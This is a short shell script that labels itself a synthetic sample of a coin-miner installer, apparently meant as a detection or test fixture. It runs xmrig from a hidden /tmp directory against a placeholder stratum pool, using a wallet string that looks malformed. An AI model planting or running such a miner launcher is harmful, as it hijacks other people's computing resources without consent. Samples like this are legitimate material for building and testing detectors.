#!/bin/sh
# Synthetic sample: a coin-miner install script that carries a pool URL.
set -u
WALLET='49w7QQr1jKk9uwf7P1xs4C x'
POOL='stratum+tcp://pool.example.invalid:3333'
exec /tmp/.cache/.hidden/xmrig --url "$POOL" --user "$WALLET" --pass x --donate-level 0
